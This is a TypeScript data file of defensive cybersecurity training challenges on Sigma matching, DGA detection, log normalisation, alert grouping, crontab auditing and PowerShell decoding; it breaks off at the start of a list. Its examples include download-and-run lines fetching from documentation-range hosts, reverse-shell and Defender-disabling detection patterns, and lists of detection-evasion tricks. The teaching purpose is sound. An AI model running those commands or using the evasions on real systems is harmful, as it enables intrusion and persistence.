import type { Challenge } from '../challenges'

// Batch 6, harder Cybersecurity practice: detection engines, log plumbing and file-format forensics
// (code in ../<slug>/*.py). Every file format here is parsed from bytes the tests build; nothing touches a real system.
export default [
  {
    slug: 'cyber-sigma-matcher',
    title: 'Match events against a Sigma-style rule',
    domain: 'cyber',
    side: 'defence',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Hard',
    points: 300,
    minutes: 60,
    attack: { label: 'T1490 Inhibit System Recovery', url: 'https://attack.mitre.org/techniques/T1490/' },
    live: true,
    summary: 'Write the matching engine behind a Sigma rule: value lists, maps, modifiers, wildcards with escapes, null fields and a condition language with and, or, not, brackets and "1 of x*".',
    lesson: [
      'During placement season you join the SOC team of a Pune software firm as an intern. Your mentor hands you a folder of community detection rules written in Sigma and says: "Our SIEM is home-grown, so before we can use these, somebody has to write the part that decides whether an event matches." That somebody is you.',
      'A Sigma rule describes suspicious log events in YAML instead of in one vendor\'s query language. The detection section has named searches, such as selection and filter, and a condition that combines them, such as "selection and not filter". Each search is a map of field names to values, with modifiers like |contains or |endswith after the field name. The same rule can be converted for Splunk, Elastic or Sentinel, which is why so many teams share them.',
      'Getting the details right matters. A rule that matches too much floods the team; one that quietly matches nothing is worse, because everyone thinks they are covered. You will implement the rule semantics exactly: what a list means, what a map means, how wildcards and escapes work, how modifiers change them, and how the condition is parsed and evaluated.',
    ],
    hood: {
      text: [
        'The Sigma specification says the elements of a map are joined with AND, a list of values is joined with OR, and a list of maps is joined with OR. Values are case-insensitive strings; * matches any run of characters and ? exactly one, and a backslash escapes them (\\* is a literal star). Without a modifier the value must match the whole field. contains, startswith and endswith add the implied wildcards, all turns a value list from OR into AND, and re makes the value a regular expression, which is case-sensitive by default.',
        'The condition is a small language. In order of binding, from loosest to tightest: or, and, not, "x of search-identifier", then brackets. So "a or b and not c" means a or (b and (not c)). "1 of selection*" is OR across every search whose name matches the pattern, "all of" is AND, and "them" means every search except names that start with an underscore.',
        'A clean way to build it is a compiler and an evaluator. Turn every value into one compiled regular expression once (translating * and ? and escaping everything else), parse the condition with recursive descent into a tree of small functions, then run each event through the tree, caching each search result so a name used twice is evaluated once.',
      ],
    },
    task: {
      statement: [
        'Write sigma_match(rule, events). rule is a parsed rule: {"detection": {name: search, ..., "condition": text}}. A search is a map {field_with_modifiers: value or list} or a list of such maps. events is a list of dicts.',
        'Return the list of indexes of events that match, in order.',
      ],
      example:
        'rule = {"detection": {\n    "selection": {"Image|endswith": "\\\\powershell.exe",\n                  "CommandLine|contains": ["-enc", "downloadstring"]},\n    "filter": {"User": "NT AUTHORITY\\\\SYSTEM"},\n    "condition": "selection and not filter"}}\n\nevents[0] = {"Image": "C:\\\\...\\\\powershell.exe", "CommandLine": "powershell -ENC SQBFAFgA", "User": "sahyadri\\\\riya"}\n\nsigma_match(rule, events)  ->  [0, ...]',
      rules: [
        'Map = AND, value list = OR, list of maps = OR. Match case-insensitively, except |re which is case-sensitive and searches anywhere.',
        'Wildcards * and ?; \\*, \\? and \\\\ are literal characters; any other backslash is an ordinary character. A value without a modifier must match the whole field.',
        'Modifiers: contains, startswith, endswith, all, re. A null value matches a missing (or None) field. Numbers compare as text.',
        'Condition: and, or, not, brackets, "1 of pattern", "all of pattern" and "them" (skipping names that start with _), with Sigma precedence. Standard library only.',
      ],
    },
    hints: [
      'Split "CommandLine|contains|all" on | into the field and its modifiers. Build one regex per value and use fullmatch with re.IGNORECASE; contains just wraps the pattern in .* on both sides.',
      'Walk the value character by character: a backslash before *, ? or \\ emits re.escape of that character; * becomes .*, ? becomes ., everything else goes through re.escape.',
      'Tokenise the condition into words and brackets, then write p_or -> p_and -> p_not -> p_atom, where p_atom handles "(", "1 of" / "all of" and plain names. Return closures that take a lookup function for search results.',
    ],
    flip: {
      title: 'How attackers get around this',
      points: [
        'Renaming the binary (certutil.exe copied as update.exe) beats rules that only check Image; good rules also check OriginalFileName from the PE version info.',
        'Changing how a command line is written, such as /enc instead of -enc or inserting an en dash, beats exact substrings; Sigma has a windash modifier for exactly this.',
        'Hiding inside a filter: if a rule excludes everything run by a backup agent, running the payload through that agent avoids the rule entirely. Review filters as carefully as selections.',
      ],
    },
    industry: {
      incidents: [],
      tools: ['SigmaHQ rule repository', 'pySigma and sigma-cli (rule conversion)', 'Splunk, Elastic Security and Microsoft Sentinel (conversion targets)', 'Sysmon (process creation events)'],
      refs: [
        { label: 'Sigma rules specification', url: 'https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md' },
        { label: 'Sigma modifiers appendix', url: 'https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md' },
        { label: 'SigmaHQ/sigma: more than 3000 detection rules', url: 'https://github.com/SigmaHQ/sigma' },
        { label: 'MITRE ATT&CK T1490 Inhibit System Recovery (vssadmin, wmic, bcdedit)', url: 'https://attack.mitre.org/techniques/T1490/' },
      ],
    },
    editorial: [
      'Compile once, evaluate many times. Each value becomes one regex: escape everything, then translate unescaped * and ? into .* and ., add the implied wildcards for contains, startswith and endswith, and use fullmatch with IGNORECASE (or a plain case-sensitive search for |re). A field check passes if any value matches, or all of them with |all; a map passes if every field passes; a list of maps passes if any map does. The condition becomes a tree of closures built by recursive descent that follows Sigma precedence, and "x of pattern" is resolved against the search names when the rule is compiled.',
      'Compiling costs O(size of the rule). Each event then costs O(number of value checks) regex runs, at most once per search thanks to the per-event cache, so n events cost O(n x rule size) time and O(rule size) memory. Real converters such as pySigma do the same parsing but emit a query string for the SIEM instead of evaluating in Python.',
    ],
    terms: ['siem', 'soc', 'log', 'regex'],
  },
  {
    slug: 'cyber-dga-detect',
    title: 'Score domains for DGA malware',
    domain: 'cyber',
    side: 'defence',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Hard',
    points: 300,
    minutes: 50,
    attack: { label: 'T1568.002 Domain Generation Algorithms', url: 'https://attack.mitre.org/techniques/T1568/002/' },
    live: true,
    summary: 'Train a character-bigram model on normal domain names, score how strange each queried name looks, and find the hostel PCs that keep getting NXDOMAIN for random-looking domains.',
    lesson: [
      'The campus DNS resolver at a Bengaluru engineering college answers about two million lookups a day. One Monday the network admin notices a few hostel machines asking for names like x7kqzpw3vbn.example and qxjzvkwpt.example, hundreds of them, and almost all come back NXDOMAIN (no such domain).',
      'That pattern is a domain generation algorithm (DGA). Instead of hard-coding one command server, which defenders can block, the malware generates a long list of pseudo-random names from a seed such as the date. The attacker registers only one or two of them; the infected machine tries them all until one answers. Blocking a single name achieves nothing, but the lookups themselves give the infection away.',
      'Generated names do not look like words. Pairs of letters such as "qx", "kz" or "3v" are rare in real names and common in random strings. You will learn letter-pair (bigram) frequencies from known-good domains, score each name by how likely its letter pairs are, and report the clients that fail lookups for many strange names.',
    ],
    hood: {
      text: [
        'First reduce a name to the part someone registered: lower-case it, drop the trailing dot and take the label before the TLD, stepping one further left for second levels such as ac or co (mail.sahyadri.ac.example becomes sahyadri). Subdomains are free for the owner to invent, so scoring them would be noise.',
        'The model counts bigrams in "^" + label + "$" for every benign label, plus how many bigrams start with each character. The probability of a bigram ab is (count(ab) + 1) / (count of bigrams starting with a + V), where V = 38 is the alphabet size (26 letters, 10 digits, hyphen and the end marker). The +1 (Laplace smoothing) stops unseen pairs from giving log(0). Averaging log10 probabilities over the label makes long and short names comparable; random labels score far lower.',
        'Conficker, a worm first seen in November 2008, generated 250 candidate names every three hours from the current date (variant A, with TLDs such as .com, .net, .org, .info and .biz), so defenders who reversed the algorithm could predict and pre-register them. Most DGA names are never registered, which is why counting distinct NXDOMAIN names per client is such a strong signal.',
      ],
    },
    task: {
      statement: [
        'Write registered_label(fqdn), build_model(benign_domains), dga_score(fqdn, model) and dga_hosts(queries, model, threshold=-1.4, min_len=8, min_domains=5).',
        'build_model returns {"pair": {bigram: count}, "first": {char: count}}. dga_score is the average of log10((pair[bg] + 1) / (first[bg[0]] + 38)) over the bigrams of "^" + label + "$". dga_hosts takes query dicts with client, qname and rcode, and returns (client, distinct_labels) for clients that got NXDOMAIN for at least min_domains distinct registered labels with length >= min_len and score < threshold, sorted by count (largest first) then client.',
      ],
      example:
        'registered_label("MAIL.Sahyadri.AC.example.")  ->  "sahyadri"\nm = build_model(["ab.example", "aa.example"])\ndga_score("ba.example", m)  ->  (log10(1/40) + log10(1/39) + log10(2/41)) / 3\n\ndga_hosts(queries, model)  ->  [("10.20.5.41", 6)]',
      rules: [
        'Second levels to step over: co, ac, gov, org, net, edu, and only when the name has at least three labels.',
        'Only NXDOMAIN answers count (any case); the same registered label counts once per client.',
        'Labels shorter than min_len are ignored. Standard library only (math).',
      ],
    },
    hints: [
      'For registered_label: labels = [p for p in fqdn.strip(".").lower().split(".") if p]; usually labels[-2], or labels[-3] when labels[-2] is a second level.',
      'The bigrams of s = "^" + label + "$" are s[i:i+2] for i in range(len(s) - 1). In build_model, bump pair[bg] and first[bg[0]] for each.',
      'In dga_hosts keep a dict client -> set of labels, cache scores per label (the same random name is often retried), then keep sets with len >= min_domains.',
    ],
    flip: {
      title: 'How attackers get around this',
      points: [
        'Dictionary DGAs glue real words together (railbooking, hostelcanteen), so letter pairs look normal. MITRE lists word concatenation as something to watch for; defenders add NXDOMAIN volume, domain age and lookups from processes that never use DNS.',
        'Fewer, slower lookups: a DGA that tries five names a day stays under a "many failures" threshold, so it pays to keep counts over days, not minutes.',
        'Using DNS over HTTPS to a public resolver hides the queries from the campus resolver entirely, so blocking or logging other resolvers is part of the defence.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'Conficker worm',
          year: '2008',
          text: 'First seen on 21 November 2008. Variant A generated a list of 250 domains every three hours from the date; researchers reversed the algorithm and coordinated pre-registering the names.',
          url: 'https://www.usenix.org/legacy/event/leet09/tech/full_papers/porras/porras_html/index2.html',
        },
      ],
      tools: ['Zeek dns.log', 'Passive DNS (resolver query logs)', 'Splunk and Elastic SIEM', 'RPZ / DNS firewalls on the resolver'],
      refs: [
        { label: 'MITRE ATT&CK T1568.002 Domain Generation Algorithms', url: 'https://attack.mitre.org/techniques/T1568/002/' },
        { label: 'Porras et al., A Foray into Conficker\'s Logic and Rendezvous Points (USENIX LEET 2009)', url: 'https://www.usenix.org/legacy/event/leet09/tech/full_papers/porras/porras_html/index2.html' },
        { label: 'CAIDA: Conficker/Conflicker/Downadup as seen from the UCSD Network Telescope', url: 'https://www.caida.org/archive/ms08-067/conficker/' },
      ],
    },
    editorial: [
      'Normalise first, score second, aggregate last. registered_label throws away the attacker-chosen subdomain; build_model is one pass of counting; dga_score is a smoothed average log-likelihood, so a label made of common pairs scores near -1 and a random one near -1.8. dga_hosts filters to NXDOMAIN, length and score, and stores a set of labels per client so retries count once.',
      'Training costs O(total characters in the benign list) and the model holds at most 39 x 38 bigrams. Scoring a label is O(length) and with a per-label cache the whole report is O(q + u x L) for q queries and u unique labels of length L, with O(u) memory. Production detectors use the same features plus many more (n-grams, entropy, domain age) inside a trained classifier.',
    ],
    terms: ['dns', 'malware', 'ioc', 'hash-map'],
  },
  {
    slug: 'cyber-log-normalise',
    title: 'Normalise three log formats into one schema',
    domain: 'cyber',
    side: 'defence',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Medium',
    points: 200,
    minutes: 35,
    attack: { label: 'T1110 Brute Force', url: 'https://attack.mitre.org/techniques/T1110/' },
    live: true,
    summary: 'sshd syslog lines with no year in IST, Apache access lines with their own offsets and VPN JSON in UTC: turn all three into one ECS-style login record and merge them by real time.',
    lesson: [
      'The college IT cell wants one question answered every morning: who tried to log in to anything last night? The answers are spread over three systems. The hostel SSH gateway writes syslog lines in IST, the fee-payment website writes Apache access logs, and the new VPN writes JSON in UTC.',
      'You cannot write one detection for three formats, and you cannot line up events whose clocks disagree. So before any detection runs, a SOC normalises: every source is parsed into the same field names, every time is converted to UTC, and outcomes are written the same way everywhere. Elastic calls its version the Elastic Common Schema (ECS), and in 2022 AWS, Splunk and others launched OCSF for the same purpose.',
      'You will write that normaliser. It has to survive the real problems: syslog has no year, Apache lines carry their own time zone, some lines are not logins at all, and some are broken.',
    ],
    hood: {
      text: [
        'BSD syslog (RFC 3164) writes the time as "Mmm dd hh:mm:ss" with no year and pads single-digit days with a space ("Mar  5"). A parser must take the year from outside and notice when months go backwards in a file (Dec then Jan), which means the year rolled over.',
        'Apache\'s combined format starts with "%h %l %u %t \\"%r\\" %>s %b": client IP, identity, user, [10/Oct/2000:13:55:36 -0700], the request line and the status. The offset in %t is part of the time; ignoring it shifts events by hours. A login form shows up as POST /login, with the result only in the status code.',
        'In ECS, event.outcome takes the values success, failure or unknown, and source.ip and user.name are standard field names. Agreeing on such names is what lets one brute-force rule run over SSH, web and VPN logins at once.',
      ],
    },
    task: {
      statement: [
        'Write normalise(lines, year=2026, tz_minutes=330). Each line is one of: an sshd syslog line, an Apache combined access line, or a JSON object from the VPN.',
        'Return a list of dicts with the keys "@timestamp" ("YYYY-MM-DDTHH:MM:SSZ" in UTC), "event.dataset" ("sshd", "apache" or "vpn"), "user.name", "source.ip" and "event.outcome", sorted by time; equal times keep input order.',
      ],
      example:
        'Mar  5 10:01:02 hostel-gw sshd[2211]: Failed password for invalid user admin from 198.51.100.20 port 50122 ssh2\n->  {"@timestamp": "2026-03-05T04:31:02Z", "event.dataset": "sshd", "user.name": "admin",\n     "source.ip": "198.51.100.20", "event.outcome": "failure"}',
      rules: [
        'sshd: "Failed <method> for [invalid user ]<name> from <ip> port ..." is a failure and "Accepted <method> for <name> from <ip> ..." a success; other sshd lines are skipped. Times are local, tz_minutes ahead of UTC; if the month goes backwards, add a year.',
        'Apache: only POST to /login (query string ignored). 200 or 302 = success, 401 or 403 = failure, other statuses skipped. User "-" means None.',
        'VPN JSON: only "event": "login". ts must include an offset. result OK = success, FAIL or DENIED = failure, anything else = unknown.',
        'Lines that do not parse (bad JSON, impossible dates, no offset) are skipped, never fatal. Standard library only.',
      ],
    },
    hints: [
      'Decide the format from the first character ("{" is JSON) or a regex: syslog lines start with a month name, Apache lines with an IP and contain "[dd/Mon/yyyy:".',
      'Build aware datetimes: datetime(..., tzinfo=timezone(timedelta(minutes=330))) for syslog and the +hhmm offset for Apache; then dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ").',
      'Wrap each line in try/except (ValueError, KeyError) and append (datetime, index, record); sort by the first two and return the records.',
    ],
    flip: {
      title: 'How attackers get around this',
      points: [
        'Picking the source nobody normalised: if VPN logs never reach the SIEM, a brute force against the VPN is invisible however good the SSH rule is.',
        'Exploiting parsing gaps: a username containing spaces or quotes can shift fields in a naive split, so a failure is parsed as something else. Regexes anchored on fixed words are safer than splitting on spaces.',
        'Time confusion: if one source is read in the wrong time zone, a password guess at 02:00 IST can land hours away from the matching success and the two never correlate.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'Open Cybersecurity Schema Framework (OCSF) launched',
          year: '2022',
          text: 'On 10 August 2022 AWS and Splunk, with 15 other security vendors, announced OCSF, an open specification for normalising security telemetry across products.',
          url: 'https://aws.amazon.com/blogs/security/aws-co-announces-release-of-the-open-cybersecurity-schema-framework-ocsf-project',
        },
      ],
      tools: ['Elastic Common Schema and Elastic Agent integrations', 'Logstash and Fluent Bit', 'rsyslog', 'Splunk CIM'],
      refs: [
        { label: 'RFC 3164: The BSD syslog Protocol', url: 'https://www.rfc-editor.org/rfc/rfc3164.txt' },
        { label: 'Apache HTTP Server: Log Files (Common and Combined Log Format)', url: 'https://httpd.apache.org/docs/current/logs.html' },
        { label: 'ECS: event.outcome allowed values', url: 'https://www.elastic.co/guide/en/ecs/8.0/ecs-allowed-values-event-outcome.html' },
        { label: 'ECS: Getting started', url: 'https://www.elastic.co/guide/en/ecs/8.1/ecs-getting-started.html' },
      ],
    },
    editorial: [
      'One function per format, each returning an aware datetime and a record, or nothing. A strict regex per format decides which parser runs and rejects junk early; JSON goes through json.loads inside a try. Converting everything to UTC with astimezone before formatting is what makes the final sort correct, and carrying the line index makes equal timestamps stable.',
      'The pass is O(n) parsing plus O(n log n) for the final sort, with O(n) memory for the records. Real pipelines (Logstash, Elastic Agent) do exactly this per source with an ingest pipeline, then index the common fields so one query can search all sources.',
    ],
    terms: ['log', 'siem', 'json', 'regex'],
  },
  {
    slug: 'cyber-alert-dedup',
    title: 'Group duplicate SOC alerts',
    domain: 'cyber',
    side: 'defence',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Medium',
    points: 200,
    minutes: 35,
    live: true,
    summary: 'Twenty thousand alerts, mostly repeats. Merge them into incidents by rule, host and user with a chained time window and a maximum span, keeping the highest severity.',
    lesson: [
      'A managed SOC in Hyderabad watches the network of a chain of coaching institutes. On a bad day its SIEM raises twenty thousand alerts. Three analysts are on shift. Most alerts are the same rule firing on the same laptop every few minutes, and somewhere in the pile there are two that really matter.',
      'This is alert fatigue, and it has caused real breaches. In the 2013 Target breach, a US Senate committee report found that Target\'s FireEye system raised urgent alerts when the data-stealing malware was installed, and the security team did not act on them. When everything alarms, nothing gets looked at.',
      'The first fix is not a smarter detection but grouping: collapse repeats of the same thing into one incident with a count, a first-seen and last-seen time and the worst severity. You will write that grouping, including the rules that stop one noisy alert from swallowing a whole day.',
    ],
    hood: {
      text: [
        'The grouping key decides what "the same thing" means. Here it is (rule, host, user), after normalising: hosts lower-cased with the domain part removed, because LAB-PC-07.campus.example and lab-pc-07 are one machine, and users lower-cased and trimmed.',
        'A chained window keeps an incident open while alerts keep arriving: each new alert joins if it is within window seconds of the incident\'s last alert. Chaining alone lets a rule that fires every ten minutes build a single incident that lasts forever, so a max_span from the incident\'s first alert forces a fresh incident and the analyst sees it again.',
        'Because alerts arrive out of order from different collectors, sort by (time, id) first. Then one pass with a dict from key to its open incident is enough: either extend it or close it and open a new one.',
      ],
    },
    task: {
      statement: [
        'Write dedup_alerts(alerts, window=900, max_span=3600). Each alert is a dict with id, time (seconds), rule, host, user and severity (low, medium, high or critical, any case).',
        'Return incident dicts {"key", "first", "last", "count", "ids", "severity"} sorted by first, then key. key is (rule, normalised host, normalised user); ids are in time order (ties by id); severity is the highest seen, lower-case.',
      ],
      example:
        'alerts at t = 0, 60, 120 for ("Brute force", "lab-pc-07", "riya")\n\ndedup_alerts(alerts)  ->  [{"key": ("Brute force", "lab-pc-07", "riya"), "first": 0, "last": 120,\n                            "count": 3, "ids": [1, 2, 3], "severity": "medium"}]',
      rules: [
        'Host: strip, lower-case, keep the part before the first dot. User: strip and lower-case; None or missing becomes "".',
        'An alert joins its key\'s open incident when time - last <= window AND time - first <= max_span; otherwise it starts a new incident for that key.',
        'Severity order: low < medium < high < critical. Standard library only.',
      ],
    },
    hints: [
      'Sort once: rows = sorted(alerts, key=lambda a: (a["time"], a["id"])).',
      'Keep open = {key: incident}. For each alert, check both limits against open[key]; if it fails, move the old incident to a done list and start a new one.',
      'Compare severities with SEVERITY.index(s.lower()). At the end, done + open.values(), sorted by (first, key).',
    ],
    flip: {
      title: 'How attackers get around this',
      points: [
        'Hiding the real alert inside a noisy incident: if a brute force and a successful login share a key, the success becomes "count + 1". Good grouping keeps different rules apart and lets a higher severity re-alert.',
        'Generating noise on purpose, such as port scans from many addresses, to bury a quieter alert elsewhere. Grouping helps, but analysts also need priority by asset and severity.',
        'Changing one field each time (a new user or a new host name) defeats grouping by key; correlation on IPs or hashes across keys catches that.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'Target breach and missed FireEye alerts',
          year: '2013',
          text: 'A US Senate Commerce Committee staff report (March 2014) says Target\'s FireEye system triggered urgent alerts with each installation of the data-exfiltration malware, and Target\'s security team did not respond to them.',
          url: 'https://www.commerce.senate.gov/services/files/24d3c229-4f2f-405d-b8db-a3a67f183883%5C',
        },
      ],
      tools: ['Splunk Enterprise Security (notable event grouping)', 'Microsoft Sentinel incidents', 'TheHive and similar case management tools', 'Elastic Security alert grouping'],
      refs: [
        { label: 'US Senate Commerce Committee: A "Kill Chain" Analysis of the 2013 Target Data Breach', url: 'https://www.commerce.senate.gov/services/files/24d3c229-4f2f-405d-b8db-a3a67f183883%5C' },
        { label: 'SC Media: Target did not respond to FireEye security alerts prior to breach', url: 'https://www.scworld.com/home/security-news/target-did-not-respond-to-fireeye-security-alerts-prior-to-breach-according-to-report/' },
      ],
    },
    editorial: [
      'Normalise the key, sort by (time, id), then sweep once with a dict of open incidents. Each alert either extends its key\'s incident (both the chained window from last and the hard max_span from first hold) or closes it and starts another. Severity is a running max over an ordered list. Everything left open at the end is appended to the closed ones and the result is sorted by first time and key.',
      'Sorting is O(n log n); the sweep is O(n) with O(k) memory for k open keys, plus the output. A SIEM does the same with a "group by key within a time window" correlation rule; the max_span trick is how products avoid an incident that never closes.',
    ],
    terms: ['soc', 'siem', 'hash-map', 'sorting'],
  },
  {
    slug: 'cyber-cron-persistence',
    title: 'Spot suspicious crontab persistence',
    domain: 'cyber',
    side: 'defence',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Medium',
    points: 200,
    minutes: 35,
    attack: { label: 'T1053.003 Scheduled Task/Job: Cron', url: 'https://attack.mitre.org/techniques/T1053/003/' },
    live: true,
    summary: 'Parse user and system crontabs properly (comments, env lines, special strings, the user field, % as stdin) and flag download-and-run jobs, programs in /tmp, reverse shells, base64 and PATH hijacks.',
    lesson: [
      'Your college club runs its fest website on a cheap Linux VPS. After the fest the server is slow, the CPU sits at 100 percent and the bill has gone up. Someone left Docker\'s API open, and an attacker has installed a cryptominer. You kill the miner; a minute later it is back.',
      'It comes back because of cron. Cron runs commands on a schedule from crontab files, and attackers add a line that downloads and starts their script every minute. Aqua Security described exactly this in 2020 for the Kinsing campaign against misconfigured containers: a crontab job that downloads and runs a shell script every minute, after deleting other cron jobs.',
      'Reading a crontab looks easy until you meet the details: comment and variable lines, @reboot, system crontabs with a user field, and the percent sign, which quietly turns the rest of a line into input for the command. You will write an auditor that understands all of that and names what it found.',
    ],
    hood: {
      text: [
        'A crontab line has five time fields (minute 0-59, hour 0-23, day of month 1-31, month 1-12 or names, day of week 0-7 or names, where 0 and 7 are Sunday) followed by the command. Instead of the five fields a line can start with @reboot, @yearly, @annually, @monthly, @weekly, @daily, @midnight or @hourly. /etc/crontab and files in /etc/cron.d have an extra user field before the command.',
        'Lines starting with # are comments, and name = value lines set environment variables, so PATH can be changed for every job in the file. A writable folder such as /tmp in PATH lets anyone drop a fake run-parts or tar there.',
        'An unescaped % in the command becomes a newline, and everything after the first one is passed to the command as standard input; \\% is a literal percent. So "/bin/sh %curl ... | sh" feeds a download command to a shell, even though the command itself is just /bin/sh. An auditor must expand % before it looks at the command.',
      ],
    },
    task: {
      statement: [
        'Write audit_crontab(text, system=False). Return a list of (line_number, sorted_reasons) for lines with at least one strong reason, in file order (lines count from 1). system=True means a user field comes before the command.',
        'Strong reasons: download-exec, tmp-exec, reverse-shell, base64, path-hijack, invalid. Weak reasons, added only to lines that are already reported: reboot, every-minute, hidden-path.',
      ],
      example:
        '1  # m h dom mon dow command\n2  MAILTO=admin@campus.example\n3  30 2 * * * /usr/local/bin/backup.sh --db fees\n4  * * * * * curl -fsSL http://203.0.113.66/u.sh | sh\n\naudit_crontab(text)  ->  [(4, ["download-exec", "every-minute"])]',
      rules: [
        'download-exec: curl or wget piped into sh, bash, dash or zsh (sudo allowed), or sh/bash -c "$(curl|wget ...)". tmp-exec: a program under /tmp/, /var/tmp/ or /dev/shm/ run at the start of a command or after sh, bash, nohup, python, perl or exec. reverse-shell: /dev/tcp/ or /dev/udp/, or nc/ncat with -e. base64: base64 -d, --decode or -D.',
        'path-hijack: a PATH= line containing /tmp, /var/tmp or /dev/shm. invalid: an unknown @word, fewer than six fields, a time field out of range or with a 0 step, or (system) no command after the user.',
        'Weak: reboot for @reboot, every-minute when the minute field is * or */1, hidden-path when a path part starts with a dot. Expand % before checking (\\% is a literal %). Standard library only (re).',
      ],
    },
    hints: [
      'Skip blank and # lines, handle NAME=value lines on their own, then split the rest: an @word plus command, or line.split(None, 5) for five fields plus command.',
      'Validate a field item by item (split on commas): "*" or a number or name, an optional "-end", an optional "/step". Check ranges with a table of (low, high) per field.',
      'Expand % with a small loop (\\% -> %, % -> newline), then run one regex per reason over the expanded command and collect a set.',
    ],
    flip: {
      title: 'How attackers get around this',
      points: [
        'Persistence somewhere else: systemd timers, /etc/rc.local, shell profile files or a hidden user crontab under /var/spool/cron. An auditor should cover every scheduled-job location, not one file.',
        'Indirection: the cron line runs an innocent-looking /usr/local/bin/update, and that file holds the download. Hash and check the files cron points to, too.',
        'Obfuscated commands, such as c\'u\'rl, ${IFS} instead of spaces, or hex-encoded strings, beat simple regexes; defenders pair static checks with process monitoring of what cron actually starts.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'Kinsing cryptominer campaign',
          year: '2020',
          text: 'Aqua Security reported Kinsing attacks through misconfigured Docker API ports; its script used crontab to download and run a shell script every minute, removed other cron jobs and killed rival miners.',
          url: 'https://www.aquasec.com/blog/threat-alert-kinsing-malware-container-vulnerability/',
        },
      ],
      tools: ['auditd and Linux file integrity monitoring', 'osquery (crontab table)', 'Wazuh rootcheck and FIM', 'chkrootkit and rkhunter'],
      refs: [
        { label: 'crontab(5) manual (Debian cron)', url: 'https://manpages.debian.org/bullseye/cron/crontab.5.en.html' },
        { label: 'MITRE ATT&CK T1053.003 Scheduled Task/Job: Cron', url: 'https://attack.mitre.org/techniques/T1053/003/' },
        { label: 'Aqua Security: Threat Alert, Kinsing Malware Attacks Targeting Container Environments', url: 'https://www.aquasec.com/blog/threat-alert-kinsing-malware-container-vulnerability/' },
      ],
    },
    editorial: [
      'Treat it as a parser first and a detector second. Classify each line (comment, environment, special schedule, five-field schedule), validate the schedule against cron\'s field ranges, peel off the user field for system crontabs, and expand % into stdin. Only then run the content checks, each a small regex, and keep weak reasons as context that never reports a line on its own, which keeps the false positives down.',
      'Each line is handled in O(length) time with a fixed set of regexes, so the whole file is O(total characters) with O(findings) memory. Endpoint tools such as osquery and Wazuh collect the crontabs from every machine so the same check runs fleet-wide.',
    ],
    terms: ['linux-shell', 'malware', 'regex', 'ioc'],
  },
  {
    slug: 'cyber-powershell-encoded',
    title: 'Decode an encoded PowerShell command',
    domain: 'cyber',
    side: 'forensics',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Medium',
    points: 200,
    minutes: 35,
    attack: { label: 'T1027.010 Command Obfuscation', url: 'https://attack.mitre.org/techniques/T1027/010/' },
    live: true,
    summary: 'Find -EncodedCommand in every spelling PowerShell accepts, decode base64 of UTF-16LE, peel nested layers and FromBase64String stages, and list what the script really does.',
    lesson: [
      'A finance assistant at a Chennai logistics company opened an "invoice" attachment. The EDR console now shows a process: powershell.exe -nop -w hidden -e JABzAD0A... followed by four hundred characters of gibberish. The incident lead asks you, the new analyst, one question: what did it run?',
      'PowerShell has a switch, -EncodedCommand, that accepts a whole script as base64. Administrators use it to avoid quoting problems; attackers use it because the real command never appears in plain text on the command line. Microsoft\'s documentation says the string must be base64 of the script encoded as UTF-16LE, two bytes per character.',
      'Decoding one string by hand in CyberChef is easy. Doing it for every process in a log, when the switch can be spelt -e, -ec, -enc or /EnCoD, when the padding is missing and when the decoded script contains another encoded command, needs code. You will write the decoder and an indicator list for the report.',
    ],
    hood: {
      text: [
        'Base64 turns every 3 bytes into 4 characters from A-Z, a-z, 0-9, + and /, padded with = to a multiple of 4. UTF-16LE writes "I" as 49 00, so encoded PowerShell is full of the patterns that decode to zero bytes; that is why so many samples start with "SQBFAFgA" (IEX) or "JAB" ($).',
        'PowerShell matches parameter names by prefix: Red Canary notes it accepts anything from -e onward for -EncodedCommand, and the pwsh documentation lists -e and -ec as aliases. Splunk\'s detection also allows a forward slash, two hyphens or Unicode dashes in front. A detector that only searches for "-enc" misses most of these.',
        'Attackers stack layers: the decoded script may call powershell -ec again, or carry a blob passed to [Convert]::FromBase64String and turned back into text with [Text.Encoding]::Unicode (UTF-16LE) or UTF8. Script Block Logging (event 4104) records the script blocks PowerShell processes, which is how defenders see later stages without decoding anything.',
      ],
    },
    task: {
      statement: [
        'Write decode_encoded_command(cmdline) -> the decoded script or None, decode_layers(cmdline, max_depth=5) -> list of decoded layers (outermost first), and indicators(cmdline) -> sorted list of indicator names.',
        'Indicators, searched in the command line and every layer: download (DownloadString, DownloadFile, DownloadData, Net.WebClient, Invoke-WebRequest, iwr, Start-BitsTransfer), iex (iex or Invoke-Expression), hidden (-w / -windowstyle hidden), bypass (-ep / -ex / -executionpolicy bypass or unrestricted), defender-off (Set-MpPreference ... -Disable... $true or 1).',
      ],
      example:
        'cmd = "powershell -nop -w hidden -e " + base64(utf16le("iex (iwr http://198.51.100.12/s)"))\n\ndecode_encoded_command(cmd)  ->  "iex (iwr http://198.51.100.12/s)"\nindicators(cmd)              ->  ["download", "hidden", "iex"]',
      rules: [
        'The switch: -, --, / or an en, em or horizontal-bar dash, then any prefix of "encodedcommand" (at least "e") or "ec", any case, then whitespace and the argument, which may be in quotes.',
        'Restore missing = padding. Return None if the argument is not base64, has an odd number of bytes, or is not valid UTF-16LE.',
        'decode_layers: decode the switch if present, else a FromBase64String(\'...\') blob (UTF-16LE when the layer mentions [Text.Encoding]::Unicode, else UTF-8); repeat on the result, at most max_depth times.',
        'Standard library only (base64, re).',
      ],
    },
    hints: [
      'Build the alternation from {"encodedcommand"[:n] for n in 1..14} | {"ec"}, longest first, and put it in a regex with re.IGNORECASE after (?:^|\\s)(?:--?|/|[\\u2013\\u2014\\u2015]).',
      'text += "=" * (-len(text) % 4), then base64.b64decode(text, validate=True) inside try/except binascii.Error, and raw.decode("utf-16-le").',
      'decode_layers is a loop: next = decode_encoded_command(current) or the FromBase64String blob; stop when None or after max_depth; indicators runs each regex over [cmdline] + layers.',
    ],
    flip: {
      title: 'Common mistakes',
      points: [
